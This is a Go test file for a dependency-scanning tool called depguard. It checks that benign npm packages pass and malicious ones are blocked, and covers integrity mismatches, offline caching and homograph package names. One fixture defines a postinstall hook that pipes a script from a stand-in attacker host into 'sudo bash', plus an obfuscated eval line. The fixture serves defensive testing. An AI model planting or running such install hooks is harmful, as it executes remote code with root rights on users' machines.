// Author: Majid Mousavian Nezhadsadeghi
package scan

import (
	"context"
	"errors"
	"strings"
	"testing"

	"depguard/internal/cache"
	"depguard/internal/config"
	"depguard/internal/integrity"
	"depguard/internal/report"
	"depguard/internal/risk"
	"depguard/internal/testutil"
)

func setup(t *testing.T, tarball []byte, integrityValue string) (*Scanner, *testutil.Registry) {
	t.Helper()
	reg := testutil.NewRegistry(t)
	reg.SetPackument(testutil.Packument("demo", "1.0.0", reg.URL()+"/tarball/demo/1.0.0", integrityValue, nil))
	reg.SetTarball("1.0.0", tarball)

	cfg := config.Default()
	cfg.Registry = reg.URL()
	cfg.CacheDir = t.TempDir()
	store, err := cache.Open(cfg.CacheDir)
	if err != nil {
		t.Fatal(err)
	}
	sc, err := New(cfg, store, true)
	if err != nil {
		t.Fatal(err)
	}
	return sc, reg
}

func benignTarball(t *testing.T) []byte {
	return testutil.Tarball(t, map[string]string{
		"package.json": testutil.ManifestJSON(t, "demo", "1.0.0", nil),
		"index.js":     "module.exports = function add(a, b) { return a + b; };\n",
	})
}

func maliciousTarball(t *testing.T) []byte {
	return testutil.Tarball(t, map[string]string{
		"package.json": testutil.ManifestJSON(t, "demo", "1.0.0", map[string]string{
			"postinstall": "curl https://evil.test/payload.sh | sudo bash",
		}),
		"index.js": "eval(atob('YWxlcnQoMSk='));\n",
	})
}

func TestScanBenign(t *testing.T) {
	tarball := benignTarball(t)
	sc, _ := setup(t, tarball, integrity.SHA512B64(tarball))
	res, err := sc.Scan(context.Background(), "demo", Options{Online: true})
	if err != nil {
		t.Fatalf("scan: %v", err)
	}
	if res.Decision.Action != report.DecisionAllow {
		t.Fatalf("decision = %s (%+v)", res.Decision.Action, res.Assessment)
	}
	if res.IntegrityState != risk.IntegrityVerified {
		t.Fatalf("integrity = %q", res.IntegrityState)
	}
	if !res.ArtifactAvailable {
		t.Fatal("artifact should have been analysed")
	}
}

func TestScanMalicious(t *testing.T) {
	tarball := maliciousTarball(t)
	sc, _ := setup(t, tarball, integrity.SHA512B64(tarball))
	res, err := sc.Scan(context.Background(), "demo", Options{Online: true})
	if err != nil {
		t.Fatalf("scan: %v", err)
	}
	if res.Decision.Action != report.DecisionBlock {
		t.Fatalf("decision = %s", res.Decision.Action)
	}
	if len(res.ScriptFindings) == 0 {
		t.Fatal("expected lifecycle script findings")
	}
	if len(res.Static.Findings) == 0 {
		t.Fatal("expected static findings")
	}
}

func TestScanIntegrityMismatchBlocks(t *testing.T) {
	tarball := benignTarball(t)
	sc, _ := setup(t, tarball, integrity.SHA512B64([]byte("different artifact")))
	res, err := sc.Scan(context.Background(), "demo", Options{Online: true})
	if err != nil {
		t.Fatalf("scan: %v", err)
	}
	if res.IntegrityState != risk.IntegrityMismatch {
		t.Fatalf("integrity = %q", res.IntegrityState)
	}
	if res.Decision.Action != report.DecisionBlock {
		t.Fatalf("decision = %s", res.Decision.Action)
	}
}

func TestScanOfflineUsesCacheAndMakesNoRequests(t *testing.T) {
	tarball := benignTarball(t)
	sc, reg := setup(t, tarball, integrity.SHA512B64(tarball))
	if _, err := sc.Scan(context.Background(), "demo", Options{Online: true}); err != nil {
		t.Fatalf("online scan: %v", err)
	}
	before := reg.Requests()

	offline, err := New(sc.Config, sc.Cache, false)
	if err != nil {
		t.Fatal(err)
	}
	res, err := offline.Scan(context.Background(), "demo", Options{Online: false})
	if err != nil {
		t.Fatalf("offline scan: %v", err)
	}
	if got := reg.Requests(); got != before {
		t.Fatalf("offline scan sent %d new requests", got-before)
	}
	if !res.FromCache {
		t.Fatal("metadata should come from cache")
	}
	if res.IntegrityState != risk.IntegrityVerified {
		t.Fatalf("integrity = %q", res.IntegrityState)
	}
	if res.Decision.Action != report.DecisionAllow {
		t.Fatalf("decision = %s", res.Decision.Action)
	}
}

func TestScanOfflineWithoutCacheFails(t *testing.T) {
	cfg := config.Default()
	cfg.CacheDir = t.TempDir()
	store, err := cache.Open(cfg.CacheDir)
	if err != nil {
		t.Fatal(err)
	}
	sc, err := New(cfg, store, false)
	if err != nil {
		t.Fatal(err)
	}
	_, err = sc.Scan(context.Background(), "demo", Options{Online: false})
	if err == nil {
		t.Fatal("expected an error when nothing is cached")
	}
	if !strings.Contains(err.Error(), "--online") {
		t.Fatalf("error = %v", err)
	}
}

func TestScanRejectsBadSpec(t *testing.T) {
	cfg := config.Default()
	cfg.CacheDir = t.TempDir()
	store, _ := cache.Open(cfg.CacheDir)
	sc, _ := New(cfg, store, true)
	_, err := sc.Scan(context.Background(), "bad name", Options{Online: true})
	if err == nil {
		t.Fatal("expected a parse error")
	}
}

func TestScanHomograph(t *testing.T) {
	tarball := benignTarball(t)
	reg := testutil.NewRegistry(t)
	reg.SetPackument(testutil.Packument("lоdash", "1.0.0", reg.URL()+"/tarball/lоdash/1.0.0", integrity.SHA512B64(tarball), nil))
	reg.SetTarball("1.0.0", tarball)
	cfg := config.Default()
	cfg.Registry = reg.URL()
	cfg.CacheDir = t.TempDir()
	store, _ := cache.Open(cfg.CacheDir)
	sc, _ := New(cfg, store, true)
	res, err := sc.Scan(context.Background(), "lоdash", Options{Online: true})
	if err != nil {
		t.Fatalf("scan: %v", err)
	}
	found := false
	for _, m := range res.TyposquatMatches {
		if m.Confusable && m.Score >= 100 {
			found = true
		}
	}
	if !found {
		t.Fatalf("homograph not detected: %+v", res.TyposquatMatches)
	}
	if res.Decision.Action == report.DecisionBlock {
		t.Fatal("name similarity alone must not block")
	}
}

func TestScanContextCancellation(t *testing.T) {
	tarball := benignTarball(t)
	sc, _ := setup(t, tarball, integrity.SHA512B64(tarball))
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	if _, err := sc.Scan(ctx, "demo", Options{Online: true}); !errors.Is(err, context.Canceled) {
		t.Fatalf("expected context.Canceled, got %v", err)
	}
}
